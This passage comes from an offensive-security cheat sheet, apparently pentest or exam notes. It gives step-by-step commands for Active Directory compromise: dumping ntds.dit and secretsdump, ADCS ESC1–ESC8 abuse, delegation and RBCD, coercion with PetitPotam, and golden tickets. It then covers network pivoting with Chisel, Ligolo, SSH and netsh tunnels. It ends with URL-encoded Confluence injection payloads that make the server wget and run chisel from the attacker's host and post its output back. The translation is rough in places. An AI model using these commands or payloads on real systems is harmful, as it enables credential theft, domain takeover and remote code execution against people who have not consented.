| `vshadow.exe -nw -p C:` | DC1 (as jeffadmin) | Create Shadow Copy of C: drive with no-writers and persist |
| `copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\windows\ntds\ntds.dit c:\ntds.dit.bak` | DC1 | Copy the ntds.dit file from shadow copy |
| `reg.exe save hklm\system c:\system.bak` | DC1 | Export SYSTEM hive from registry |
| `impacket-secretsdump -ntds ntds.dit.bak -system system.bak LOCAL` | Kali (attacker) | Extract all password hashes and Kerberos keys from ntds.dit |

---

### 8.23.2 Additional tips and alternative methods

| Method/point                       | Description                                                                                                               | Related section                        |
| ------------------------------ | --------------------------------------------------------------------------------------------------------------------- | -------------------------------- |
| DCSync                         | Alternative method to extract credentials without copying ntds.dit file - Mimikatz is used with lsadump::dcsync | 24.2.2 (as a stealthier method) |
| Session 0 Isolation            | Processes created by WMI run in Session 0 (isolation from desktop user)                                    | 24.1.1                           |
| UAC Remote Restrictions        | It does not apply to domain users - possibility of full privilege lateral movement                                               | 24.1.1                           |
| Port 445 (SMB)                 | Required for Pass-the-Hash and PsExec                                                                                 | 24.1.2, 24.1.3                   |
| Port 135 (RPC)                 | Required for WMI and DCOM                                                                                             | 24.1.1, 24.1.6                   |
| Ports 5985/5986 (WinRM)        | Required for WinRS and PowerShell Remoting                                                                            | 24.1.1                           |
| ADMIN$ Share                   | Required for PsExec and Pass-the-Hash                                                                                 | 24.1.2, 24.1.3                   |
| krbtgt Password Change         | It changes only when domain functional level is upgraded (not automatically)                                            | 24.2.1                           |
| Golden Ticket vs Silver Ticket | Golden Ticket: TGT for the entire domain; Silver Ticket: TGS for a specific service                                               | 24.2.1                           |
| Overpass vs Pass-the-Hash      | Overpass: NTLM hash → Kerberos ticket; Pass-the-Hash: Direct use of NTLM hash                                     | 24.1.4 vs 24.1.3                 |
| Kerberos vs NTLM               | Using hostname → Kerberos; Use IP → NTLM                                                                  | 24.2.1 (Listing 40)              |






## 8.24 ADCS — Certificate Service Attack (ESC1..ESC8)

```bash
# Complete count of CA and Templates
certipy-ad find -u user@corp.local -p 'Pass' -dc-ip $DC -vulnerable -stdout
certipy-ad find -u user@corp.local -p 'Pass' -dc-ip $DC -output adcs

# ESC1 — Template with ENROLLEE_SUPPLIES_SUBJECT + Client Auth
certipy-ad req -u user@corp.local -p 'Pass' -ca 'CORP-CA' -template 'VulnTemplate' \
  -upn 'administrator@corp.local' -dns 'dc.corp.local' -dc-ip $DC
certipy-ad auth -pfx administrator.pfx -dc-ip $DC

# ESC2 — Any Purpose / SubCA
certipy-ad req -u user@corp.local -p 'Pass' -ca 'CORP-CA' -template 'AnyPurpose' -dc-ip $DC -upn administrator@corp.local

# ESC3 — Certificate Request Agent
certipy-ad req -u user@corp.local -p 'Pass' -ca 'CORP-CA' -template 'AgentTemplate' -dc-ip $DC
certipy-ad req -u user@corp.local -p 'Pass' -ca 'CORP-CA' -template 'UserTemplate' \
  -on-behalf-of 'corp\administrator' -pfx agent.pfx -dc-ip $DC

# ESC4 — Write to Template
certipy-ad template -u user@corp.local -p 'Pass' -template 'VulnTemplate' -dc-ip $DC -write-default-configuration

# ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 ON CA
certipy-ad req -u user@corp.local -p 'Pass' -ca 'CORP-CA' -template 'User' -upn 'administrator@corp.local' -dc-ip $DC

# ESC7 — ManageCA / ManageCertificates
certipy-ad ca -u user@corp.local -p 'Pass' -ca 'CORP-CA' -dc-ip $DC -add-officer attacker
certipy-ad ca -u user@corp.local -p 'Pass' -ca 'CORP-CA' -dc-ip $DC -issue-request <ID>

# ESC8 — NTLM Relay to Web Enrollment / CES
ntlmrelayx.py -t http://ca.corp.local/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController
# Then coerce the DC machine with PetitPotam/PrinterBug
```

| ESC | Condition | Result |
|---|---|---|
| ESC1 | EnrolleeSuppliesSubject + Client Auth | Impersonate any user |
| ESC2 | Any Purpose / SubCA | Certificate for any purpose |
| ESC3 | Certificate Request Agent | On-Behalf-Of |
| ESC4 | Write on Template | Convert to ESC1 |
| ESC5 | Write on the CA Object | CA control |
| ESC6 | SubjectAltName2 | Custom UPN |
| ESC7 | ManageCA | Issuing a fake certificate |
| ESC8 | HTTP Enrollment + NTLM Relay | DC certificate |

## 8.25 Delegation — Unconstrained / Constrained / RBCD

```bash
# 1. counting
impacket-findDelegation corp.local/user:pass -dc-ip $DC
Get-DomainComputer -Unconstrained
Get-DomainUser -TrustedToAuth

# 2. Unconstrained: Coerce → TGT in host memory
# Get admin access on the Delegation host, then:
Rubeus.exe monitor /interval:5 /nowrap
# From Kali: PrinterBug/PetitPotam
python3 printerbug.py corp.local/user:pass@target.corp.local $LHOST
# Then export and use the ticket
Rubeus.exe dump /service:krbtgt /nowrap

# 3. Constrained: S4U2Self + S4U2Proxy
impacket-getST -spn cifs/dc.corp.local -impersonate administrator corp.local/svc:pass -dc-ip $DC
export KRB5CCNAME=administrator@cifs_dc.corp.local@CORP.LOCAL.ccache
impacket-psexec -k -no-pass dc.corp.local

# 4. RBCD — write msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-addcomputer corp.local/user:pass -dc-ip $DC -computer-name 'EVIL$' -computer-pass 'Pass123!'
rbcd.py -delegate-from 'EVIL$' -delegate-to 'DC$' -action write -dc-ip $DC corp.local/user:pass
impacket-getST -spn cifs/dc.corp.local -impersonate administrator corp.local/'EVIL$':'Pass123!' -dc-ip $DC
```

## 8.26 Coercion — Forcing the machine to authenticate

```bash
# PetitPotam (MS-EFSRPC)
python3 PetitPotam.py -u user -p pass -d corp.local $LHOST dc.corp.local
# PrinterBug (MS-RPRN)
python3 printerbug.py corp.local/user:pass@dc.corp.local $LHOST
# DFSCoerce
python3 dfscoerce.py -u user -p pass $LHOST dc.corp.local
# CoerceAuth (multi-protocol)
coercer -u user -p pass -d corp.local --target dc.corp.local -l $LHOST
```

```text
# Golden chain
Coerce (DC → LHOST) → ntlmrelayx to ADCS (ESC8) → DC certificate → DCSync
Coerce → ntlmrelayx to LDAP (SMB signing off) → RBCD → Impersonate
Coerce               →  Responder  →  Net-NTLMv2  →  Crack/Relay
```

## 8.27 ACL Abuse — Table Edges

| ACE | Abuse | Order |
|---|---|---|
| GenericAll (User) | Reset Password / Targeted Kerberoast | `net user victim NewPass /domain` |
| GenericAll (Computer) | RBCD | `rbcd.py` |
| GenericAll (Group) | AddMember | `net group "Domain Admins" user /add /domain` |
| WriteDACL | Grant DCSync | `dacledit.py -action write -rights DCSync` |
| WriteOwner | Change ownership → WriteDACL | `owneredit.py` |
| ForceChangePassword | Change the password without knowing the password | `net user victim NewPass /domain` |
| GenericWrite (User) | Targeted Kerberoast (SPN) | `targetedKerberoast.py` |
| AddKeyCredentialLink | Shadow Credentials | `pywhisker.py` / `Whisker.exe` |
| WriteSPN | Kerberoast | `Set-DomainObject -Set @{serviceprincipalname='x/y'}` |
| AllExtendedRights | DCSync / Reset | `secretsdump.py` |
| GpLink | GPO Abuse | `SharpGPOAbuse.exe` |

```bash
# DCSync
impacket-secretsdump corp.local/user:pass@dc.corp.local -just-dc-ntlm
# Shadow Credentials
pywhisker.py -d corp.local -u user -p pass --target victim --action add
certipy-ad auth -pfx victim.pfx -dc-ip $DC
# Targeted Kerberoast
targetedKerberoast.py -d corp.local -u user -p pass --request
```

## 8.28 Trusts, Forest and SID History

```bash
# Trust count
nltest /domain_trusts /all_trusts /v
Get-DomainTrust -Domain corp.local
# Trust Key (requires DA in the source domain)
impacket-secretsdump -just-dc corp.local/da:pass@dc -target-domain child.corp.local
# Golden Ticket with SID History between domains
impacket-ticketer -nthash <krbtgt_hash> -domain-sid <SID> -domain corp.local \
  -extra-sid <child_SID>-519 administrator
# Cross-forest: sidHistory + krbtgt trust key
```

## 8.29 Exchange / SCCM / Domain Vulnerabilities

```bash
# Exchange
# ProxyLogon (CVE-2021-26855) / ProxyShell (CVE-2021-34473) / ProxyNotShell
nuclei -u https://mail.corp.local -t http/cves/2021/CVE-2021-34473.yaml
# PrivExchange — Coerce Exchange to Relay
python3 privexchange.py -ah $LHOST mail.corp.local -u user -p pass -d corp.local

# SCCM
# Count: SharpSCCM / sccmhunter
python3 sccmhunter.py find -u user -p pass -d corp.local -dc-ip $DC
python3 sccmhunter.py http -u user -p pass -d corp.local -dc-ip $DC
# NAA Credentials in Collection Variables / Task Sequence

# Zerologon / noPac / PrintNightmare
python3 zerologon_tester.py DC 10.0.0.10
noPac.py corp.local/user:pass -dc-ip $DC --impersonate administrator -dc-host dc.corp.local
```

## 8.30 DNS and hidden domain layers

```bash
# ADIDNS — Internal DNS records
adidnsdump -u 'corp\user' -p pass dc.corp.local -r
# Add record for WPAD/NBNS poisoning in test environment
# (requires GenericAll on Zone)
```

```text
# BloodHound — Key Queries
MATCH p=shortestPath((u:User {name:"USER@CORP.LOCAL"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})) RETURN p
MATCH (u:User)-[:HasSIDHistory*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}) RETURN u
MATCH p=(c:Computer)-[:AllowedToDelegate]->(t:Computer) RETURN p
MATCH (u:User {hasspn:true}) RETURN u
MATCH (u:User {dontreqpreauth:true}) RETURN u
MATCH p=(g:Group)-[:WriteDacl|GenericAll|WriteOwner|Owns*1..]->(x) RETURN p
```

**AD Priority:** (1) Valid Credential → Enum, (2) ADCS and Delegation, (3) ACL, (4) Coercion+Relay, (5) DCSync. Confirm each step with BloodHound to find the shortest path.


# 9. Pivoting and Tunneling

## 9.1 Chisel

```bash
# Kali
./chisel server -p 12345 --reverse

# Target
./chisel client 10.10.14.107:12345 R:0.0.0.0:1080:socks

# Kali
echo "socks5 127.0.0.1 1080" | sudo tee -a /etc/proxychains4.conf
proxychains nmap -sT -Pn 10.10.10.0/24
```

## 9.2 Ligolo-ng (the most durable)

```bash
# Kali
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
sudo ligolo-proxy -selfcert

# Target
./agent -connect 10.10.14.107:11601 -ignore-cert

# Ligolo console
session -> 1
start

# Kali
sudo ip route add 10.10.10.0/24 dev ligolo
```

**Listener Add in Ligolo:**

```
session
1
start
listener_add --addr 0.0.0.0:9999 --to 127.0.0.1:9999
```

**listener_add (to access internal target services through tunnel):**

In the Ligolo console:

```text
listener_add --addr 0.0.0.0:9999 --to 127.0.0.1:9999
listener_add --addr 0.0.0.0:8080 --to 127.0.0.1:8080
```

Then on Kali:

```bash
python3 -m http.server 9999
```

And from the target or pivot side, `LHOST:9999` will be available.

## 9.3 MSF autoroute + socks_proxy

```bash
run autoroute -s 10.10.10.0/24
background
use auxiliary/server/socks_proxy
set SRVPORT 1080
run -j
```

## 9.4 SSH Dynamic Forwarding

```bash
ssh -i /tmp/key -D 1080 -o StrictHostKeyChecking=no root@10.10.110.100
```

## 9.5 SSH Remote Port Forward

```bash
ssh -f -N -R 8000:localhost:8000 kali@LHOST
ssh -i id_rsa dev@TARGET -L 8000:127.0.0.1:8000
```

## 9.6 Netsh PortProxy

```powershell
netsh interface portproxy add v4tov4 listenport=9999 listenaddress=LOCAL_IP connectport=5985 connectaddress=REMOTE_IP
netsh advfirewall firewall add rule name="port_forward_winrm_9999" protocol=TCP dir=in localip=LOCAL_IP localport=9999 action=allow
netsh interface portproxy show all
netstat -anp TCP | Select-String "2222"
```

**SSH portproxy variant (port 2222):**

```powershell
netsh interface portproxy add v4tov4 listenport=2222 listenaddress=10.10.10.10 connectport=22 connectaddress=REMOTE_IP
netsh advfirewall firewall add rule name="port_forward_ssh_2222" protocol=TCP dir=in localip=10.10.10.10 localport=2222 action=allow
```

```bash
curl -i http://LOCAL_IP:9999/wsman
curl -i http://10.10.10.10:2222/wsman
```

### 9.6.1 Actual example — WinRM on port 8888 + SSH on 2222

Behind-the-scenes Windows machine (10.10.10.10) accessing the internal destination (10.4.50.215):

```powershell
netsh interface portproxy add v4tov4 listenport=8888 listenaddress=10.10.10.10 connectport=5985 connectaddress=10.4.50.215
netsh interface portproxy show all
netstat -anp TCP | Select-String "2222"
netsh advfirewall firewall add rule name="port_forward_ssh_2222" protocol=TCP dir=in localip=10.10.10.10 localport=2222 action=allow
```

**Test from Kali side (when port 2222 is forwarded to internal SSH):**

```bash
curl -i http://10.10.10.10:2222/wsman
```

---


## 9.7 First step: diagnosis (find out which tunnel to enter)

### 9.7.1 First, see where you are and what network you see

| Command                                                             | Where to run it?         | What do you understand                                                     | If you see this → what tunnel should you make?                                        |
| ------------------------------------------------------------------- | ---------------------- | --------------------------------------------------------------- | -------------------------------------------------------------------- |
| `ip addr` or `ifconfig`                                             | Hacked car           | How many network cards does it have?                                          | **If you see 2 network cards** → It means that it is connected to 2 networks! You have to pivot       |
| `ip route` or `route print`                                         | Hacked car           | What networks does it know?                                          | **If you see a new subnet** (for example 10.4.50.0) → you should go to it            |
| `cat /var/atlassian/application-data/confluence/confluence.cfg.xml` | Hacked car           | Find the PostgreSQL database credentials in the Confluence configuration file |                                                                      |
| `ping 10.4.50.215`                                                  | Hacked car           | Does that internal network have ping?                                   | **If it pings but it doesn't reach from Kali** → you need to make a tunnel                |
| `nc -zv 10.4.50.215 22`                                             | Hacked car           | Are the internal ports open?                                        | **If it was open from the hacked machine but not from Kali** → 100% you have to tunnel |
| whoami;hostname;ipconfig                                            | Hacked machine <br> Windows |                                                                 |                                                                      |

---

### 9.7.2 See what tools are on the hacked car

| Command                              | Where to run it?        | What do you understand                | If you see this → what tunnel should you make?                           |
| ------------------------------------ | --------------------- | -------------------------- | ------------------------------------------------------- |
| `which ssh`                          | Hacked Machine (Linux) | Does it have SSH?                  | **if it has** → SSH Tunneling (-L, -R, -D)               |
| `which socat`                        | Hacked Machine (Linux) | Does it have Socat?                | **If it has** → Socat Port Forward                       |
| `where ssh`                          | Hacked machine (Windows) | Does it have OpenSSH client?       | **if it has** → ssh.exe Tunneling                        |
| `dir C:\Windows\System32\*.exe`      | Windows                | Is it netsh or plink?        | **If it was netsh** → Netsh Portproxy                     |
| `curl --version` or `wget --version` | Linux                | Can you download the tool? | **If not** → You have to download it from Kali (Chisel, Plink) |

```cmd
dir | findstr net
| findstr /i "net svc driver"
```

```powershell
| Select-String "ssh"
```

---

### 9.7.3 See what ports the firewall has closed

| Command                               | Where to run it? | What do you understand                 | If you see this → what tunnel should you make?                                     |
| ------------------------------------- | -------------- | --------------------------- | ----------------------------------------------------------------- |
| `sudo ss -tulnp` or `netstat -ano`    | Hacked car   | What ports are open?          | **If only 8090 was open** → HTTP Tunneling (Chisel)                |
| `nmap -p22,80,443,8080 10.10.10.10` | Kali           | What ports open from the outside? | **If SSH (22) was closed but web (8090) was open** → Chisel or Plink |
| `cat /etc/iptables/rules.v4`          | Linux         | Firewall rules              | **If outbound was limited** → Remote Port Forward (-R)             |

---

### 9.7.4 See if there is DPI or not

| Command                          | Where to run it? | What do you understand                | If you see this → what tunnel should you make?                                 |
| -------------------------------- | -------------- | -------------------------- | ------------------------------------------------------------- |
| `ssh kali@10.10.10.10`         | Hacked car   | Does SSH work directly? | **if timeout or reset** → DPI is there! Go to Chisel |
| `curl http://10.10.10.10/test` | Hacked car   | Does HTTP work?       | **If HTTP is rejected but not SSH** → HTTP Tunneling (Chisel)       |
| `nslookup google.com`            | Hacked car   | Does DNS work?            | **If only DNS works** → DNS Tunneling (dnscat2)             |

---

## 9.8 Quick decision making map

```
start (you hacked a car)
  │
  ├─► ip addr → Did you see 2 network cards?
  │     ├─► YES → There is an internal network that Kali does not see → You have to pivot
  │     └─► NO → Maybe it's just an internal service
  │
  ├─► nc -zv 10.x.x.x 22 → Ping/port range from hacked machine?
  │ ├─► YES but not from Kali → You have to tunnel
  │     └─► NO → Maybe that service is turned off
  │
  ├─► which ssh → Does it have SSH?
  │     ├─► YES → SSH Tunneling (the simplest)
  │     └─► NO → Socat or Chisel or Plink
  │
  ├─► ssh to Kali → did it work
  │     ├─► YES → Local Port Forward (-L) or Dynamic (-D)
  │     └─► NO (timeout/reset) → There is DPI!
  │ ├─► HTTP interval? → Chisel
  │ └─► only DNS interval? → dnscat2
  │
  └─► Windows and do you have RDP?
        ├─► YES → Netsh (if you are admin) or Plink
        └─► NO → Continue review
```

---

## 9.9 Second stage: attack (tunneling)

```
How is the firewall?
  │
  ├─► Can you hit the target from Kali (SSH)? (open outbound)
  │                                                                                 │
  │ ├─► Do you only want a special service? ────────────► -L
  │ └─► Want to see the entire internal network? ──────► -D + Proxychains
  │
  └─► Can't ssh, only the target can connect to Kali? (closed inbound)
        │
        ├─► Do you only want a special service? ────────────► -R
        └─► Want to see the entire internal network? ──────► -R Dynamic + Proxychains

Test 1: ssh user@10.10.10.10 → on Kali
       └──► did it work? → outbound open → Go for -L or -D

Test 2: ssh kali@10.10.10.10 → on CONFLUENCE
       └──► did it work? → inbound close → Go for -R or -R Dynamic
	kali          nc -lnvp 4444
	confluence    nc -zv 10.10.10.10 4444
```

| P                       | `-L` Local Port Forward | `-D` Dynamic Port Forward |  `-R` Remote Port Forward |          `-R` Dynamic (SOCKS)         |
| ----------------------- | :---------------------: | :-----------------------: | :-----------------------: | :-----------------------------------: |
| **full name**            |  Local Port Forwarding  |  Dynamic Port Forwarding  |   Remote Port Forwarding  |     Remote Dynamic Port Forwarding    |
| **toward the tunnel**            |     front (color → target)    |      front (color → target)     |    **Rear** (Target → Kali)   |          **Rear** (Target → Kali)         |
| **Who SSH's?**      |           Kali          |            Kali           |      **hacked car**     |            **hacked car**           |
| **Where does the port open?** |       Hacked car      |        Hacked car       |          **Kali**         |                **Kali**               |
| **How many destinations?**           |  Only **1** to (IP:Port) |  **Unlimited** (any port/IP) |   Only **1** to (IP:Port)  |        **Unlimited** (any port/IP)       |
| **Proxy Type**          |        TCP direct       |        SOCKS5 proxy       |         TCP direct        |              SOCKS5 proxy             |
| **Need Proxychains?**   |          ❌ No          |           Yes           |           ❌ No           |                 Yes                 |
| **How is the firewall?**      |       Open Outbound      |        Open Outbound       |      **Inbound Closed**     |            **Inbound Closed**           |
| **time of use**        |    A special internal service   |       The entire internal network       | You cannot bind to the target | You can't bind, but you want the whole network |

| Command                                                               | Meaning                                                                           |
| --------------------------------------------------------------------- | --------------------------------------------------------------------------------- |
| `ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215` | "Open port 4455 on CONFLUENCE, send everything to 172.16.50.217:445"           |
| `ssh -N -D 0.0.0.0:9999 database_admin@10.4.50.215`                   | "Create a SOCKS proxy on port 9999 that accepts any destination"                         |
| `ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@10.10.10.10`        | "SSH from CONFLUENCE to KALI, and open port 2345 on KALI to go to the database" |
| `ssh -N -R 9998 kali@10.10.10.10`                                   | "SSH from CONFLUENCE to KALI, and create a SOCKS proxy on KALI port 9998"      |

```bash
tail /etc/proxychains4.conf
```
### 9.9.1 Attack 1: Socat Port Forward (simplest - Linux)
**🎯 When used:** Socat is on a hacked machine. You want to connect a Kali port to an internal port.

| Step | Where to run it? | What order do you give?                                                 | Why (simple)                                                        |
| ---- | -------------- | ------------------------------------------------------------- | ------------------------------------------------------------------ |
| 1    | Hacked car   | `which socat`                                                 | "See if you have socat"                                            |
| 2    | Hacked car   | `socat -ddd TCP-LISTEN:2345,fork TCP:10.4.202.215:5432`       | "Listen on port 2345, send whatever comes to port 5432 of the internal database" |
| 3    | Kali           | `psql -h 10.10.10.10 -p 2345 -U postgres`                  | "Connect to the hacked machine (like a gateway) to access the database"        |
| 4    | Kali           | `hashcat -m 12001 hs.hash /usr/share/wordlists/fasttrack.txt` | crack hash                                                             |
- `database_admin` → Most likely DB / SSH / infra
- `rdp_admin` → possibility of Windows / RDP
- `hr_admin` → usually has no real technical place
- `admin` → Confluence app only

---

### 9.9.2 Attack 2: SSH Local Port Forward (-L)
**🎯 When used:** SSH on the machine is hacked and you want to see an internal service (like SMB) from Kali.

| Step | Where to run it? | What order do you give?                                                         | Why (simple)                                                                            |
| ---- | -------------- | --------------------------------------------------------------------- | -------------------------------------------------------------------------------------- |
| 1    | Hacked car   | `ssh database_admin@10.4.50.215`                                      | "First, see if you can SSH into the database server"                                            |
| 2    | Hacked car   | `ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215` | "Open port 4455 on the hacked machine, send everything to the internal SMB server (172.16.50.217)" |
| 3    | Kali           | `smbclient -p 4455 -L //10.10.10.10/ -U admin`                      | "Connect to the hacked machine on port 4455 to reach the internal fileshare"                       |

---

### 9.9.3 Attack 3: SSH Dynamic Port Forward (-D) + Proxychains
**🎯 When used:** You want to connect to **any port** on the internal network, not just one.

| Step | Where to run it? | What order do you give?                                                               | Why (simple)                                                                   |
| ---- | -------------- | --------------------------------------------------------------------------- | ----------------------------------------------------------------------------- |
| 1    | Hacked car   | `ssh -N -D 0.0.0.0:9999 database_admin@10.4.50.215`                         | "Create a SOCKS proxy on port 9999 so that everything we send passes through the SSH tunnel"         |
| 2    | Kali           | `sudo nano /etc/proxychains4.conf` → Add `socks5 10.10.10.10 9999` | "Tell Kali to use this gateway (the hacked machine) to go to the internal network" |
| 3    | Kali           | `proxychains smbclient -L //172.16.50.217/`                                 | "Go to the internal network through the gateway you made"                                    |
| 4    | Kali           | `proxychains nmap -sT -Pn 172.16.50.217`                                    | "scan through the gateway with nmap"                                               |
```bash
tail /etc/proxychains4.conf
```
socks5 127.0.0.1 9998

---

### 9.9.4 Attack 4: SSH Remote Port Forward (-R)
**🎯 When used:** The firewall does not allow you to bind anything on the hacked machine. You can only **connect to Kali** from a hacked machine.

| Step | Where to run it? | What order do you give?                                                  | Why (simple)                                                                     |
| ---- | -------------- | -------------------------------------------------------------- | ------------------------------------------------------------------------------- |
| 1    | Kali           | `sudo systemctl start ssh`                                     | "Turn on the SSH server on Kali so that the hacked machine can connect to you"                 |
| 2    | Hacked car   | `python3 -c 'import pty; pty.spawn("/bin/bash")'`              | "Make the shell beautiful so that SSH works"                                                 |
| 3    | Hacked car   | `ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@10.10.10.10` | "Connect to Kali from the hacked machine, and open Kali port 2345 to go to the database" |
| 4    | Kali           | `psql -h 127.0.0.1 -p 2345 -U postgres`                        | "On Kali itself, connect to port 2345, as if the database is here!"                      |

---

### 9.9.5 Attack 5: SSH Remote Dynamic Port Forwarding (-R for SOCKS)
**🎯 When used:** You want to connect from Kali to the **entire internal network**, but you can only connect to Kali from the hacked machine.

| Step | Where to run it? | What order do you give?                                                                                                                                                                                                                                                 | Why (simple)                                                        |
| ---- | -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------ |
| 1    | Hacked car   | `ssh -N -R 9998 kali@10.10.10.10`                                                                                                                                                                                                                           | "Connect to Kali and create a SOCKS proxy on Kali port 9998"          |
| 2    | Kali           | `sudo nano /etc/proxychains4.conf` → `socks5 127.0.0.1 9998`                                                                                                                                                                                                  | "Tell Kali to use its own port 9998 to go to the internal network" |
| 3    | Kali           | `proxychains nmap -sT -Pn 10.4.50.64`<br><br>`proxychains nmap -vvv -sT --top-ports=20 -Pn -n 10.4.50.64`<br><br>`for port in $(seq 9050 9100); do echo -n "Port $port: "; proxychains nc -zv -w 3 10.4.220.64 $port 2>&1 \| grep -E "open\|succeeded"; done` | "Scan internal network from reverse tunnel"                              |

---

### 9.9.6 Attack 6: sshuttle (VPN-like)
**🎯 When used:** You want to act as if you are connected to the internal network with a VPN. Everything works directly without proxychains.

| Step | Where to run it? | What order do you give?                                                               | Why (simple)                                                              |
| ---- | -------------- | --------------------------------------------------------------------------- | ------------------------------------------------------------------------ |
| 1    | Hacked car   | `socat TCP-LISTEN:2222,fork TCP:10.4.50.215:22`                             | "Open a port 2222 on the hacked machine to go to the SSH database"             |
| 2    | Kali           | `sshuttle -r database_admin@10.10.10.10:2222 10.4.50.0/24 172.16.50.0/24` | "Create a VPN tunnel so that all traffic from the hacked machine goes to these 2 networks" |
| 3    | Kali           | `smbclient -L //172.16.50.217/`                                             | "Connect directly! No need for proxychains anymore"                          |

---

### 9.9.7 Attack 7: Windows with ssh.exe
**🎯 When it is used:** Windows has been hacked and it has an OpenSSH client (Windows 10 and later).

| Step | Where to run it? | What order do you give?                             | Why (simple)                                         |
| ---- | -------------- | ----------------------------------------- | --------------------------------------------------- |
| 1    | Windows         | `where ssh`                               | "Check if it has ssh.exe"                           |
| 2    | Windows         | `ssh.exe -V`                              | "Check that the version is above 7.6"                         |
| 3    | Windows         | `ssh -N -R 9998 kali@10.10.10.10`       | "Connect to Kali and create SOCKS proxy on Kali"        |
| 4    | Kali           | `proxychains smbclient -L //10.4.50.215/` | "Use Windows tunnel to go to internal network" |

---

### 9.9.8 Attack 8: Windows with Plink (without OpenSSH)
**🎯 When it is used:** It is Windows, but it does not have OpenSSH. You only have webshell or reverse shell.

| Step | Where to run it? | What order do you give?                                                                                      | Why (simple)                                                   |
| ---- | -------------- | -------------------------------------------------------------------------------------------------- | ------------------------------------------------------------- |
| 1    | Kali           | `sudo cp /usr/share/windows-resources/binaries/plink.exe /var/www/html/`                           | "Put Plink on Kali's web server to download"                  |
| 2    | Kali           | `sudo systemctl start apache2`                                                                     | "Start the web server"                                          |
| 3    | Windows         | `powershell wget -Uri http://10.10.10.10/plink.exe -OutFile C:\Windows\Temp\plink.exe`           | "Download Plink from Kali"                                  |
| 4    | Windows         | `C:\Windows\Temp\plink.exe -ssh -l kali -pw [PASS] -R 127.0.0.1:9833:127.0.0.1:3389 10.10.10.10` | "Connect to Kali and connect port 9833 on Kali to Windows RDP" |
| 5    | Kali           | `xfreerdp /u:admin /p:pass /v:127.0.0.1:9833`                                                      | "Connect to Kali itself on port 9833 to reach Windows RDP!"     |

---

### 9.9.9 Attack 9: Windows with Netsh
**🎯 when used:** Windows and you are **admin**. You want to connect a port on Windows to an internal server.

| Step | Where to run it? | What order do you give?                                                                                                                  | Why (simple)                                                       |
| ---- | -------------- | ------------------------------------------------------------------------------------------------------------------------------ | ----------------------------------------------------------------- |
| 1    | Windows         | `netsh interface portproxy add v4tov4 listenport=2222 listenaddress=10.10.10.10 connectport=22 connectaddress=10.4.105.215` | "Open port 2222 on Windows, send everything to port 22 of the database" |
| 2    | Windows         | `netsh interface portproxy show all`                                                                                           | "Check that the settings are saved correctly"                                    |
| 3    | Windows         | `netsh advfirewall firewall add rule name="fwd" protocol=TCP dir=in localport=2222 action=allow`                               | "Tell Windows Firewall to allow port 2222 to open"                |
| 4    | Kali           | `ssh database_admin@10.10.10.10 -p 2222`                                                                                     | "Connect directly to Windows on port 2222 to access the internal database"  |
Deleting the firewall rule with Netsh
```powershell
netsh advfirewall firewall delete rule name="fwd"
```
Deleting the port forwarding rule with Netsh
```powershell
netsh interface portproxy del v4tov4 listenport=2222 listenaddress=10.10.10.10
```
---

### 9.9.10 Attack 10: HTTP Tunneling with Chisel (bypass DPI)
**🎯 When used:** Only port 8090 (web) is open and DPI blocks everything. SSH is not working.

| Step | Where to run it? | What order do you give?                                                                                            | Why (simple)                                                 |
| ---- | -------------- | -------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------- |
| 1    | Kali           | `sudo cp $(which chisel) /var/www/html/`                                                                 | "Put Chisel on the web server"                                |
| 2    | Kali           | `sudo systemctl start apache2`                                                                           | "Start the web server"                                        |
| 3    | Hacked car   | `wget 10.10.10.10/chisel -O /tmp/chisel && chmod +x /tmp/chisel`                                       | "Download Chisel from Kali"                               |
| 4    | Kali           | `chisel server --port 8080 --reverse`                                                                    | "Start a Chisel server on Kali waiting to connect"   |
| 5    | Hacked car   | `/tmp/chisel client 10.10.10.10:8080 R:socks`                                                          | "Connect to Kali via HTTP and create a SOCKS proxy on Kali" |
| 6    | Kali           | `ss -ntplu`                                                                                              | "Check port 1080 (SOCKS) on Kali is opened"                  |
| 7    | Kali           | `ssh -o ProxyCommand='ncat --proxy-type socks5 --proxy 127.0.0.1:1080 %h %p' database_admin@10.4.50.215` | "Go to the internal network with SSH from the Chisel tunnel"                  |
download
```bash
curl http://10.10.10.10:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27wget%2010.10.10.10/chisel%20-O%20/tmp/chisel%20%26%26%20chmod%20%2Bx%20/tmp/chisel%27%29.start%28%29%22%29%7D/
```
start service
```bash
curl http://10.10.10.10:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27wget%2010.10.10.10/chisel%20-O%20/tmp/chisel%20%26%26%20chmod%20%2Bx%20/tmp/chisel%27%29.start%28%29%22%29%7D/
```
run service
```bash
curl http://10.10.10.10:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27/tmp/chisel%20client%2010.10.10.10:8080%20R:socks%27%29.start%28%29%22%29%7D/
```
check the error
```bash
curl http://10.10.10.10:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27/tmp/chisel%20client%2010.10.10.10:8080%20R:socks%20%26%3E%20/tmp/output%20%3B%20curl%20--data%20@/tmp/output%20http://10.10.10.10:8080/%27%29.start%28%29%22%29%7D/
```


---

### 9.9.11 Attack 11: DNS Tunneling with dnscat2
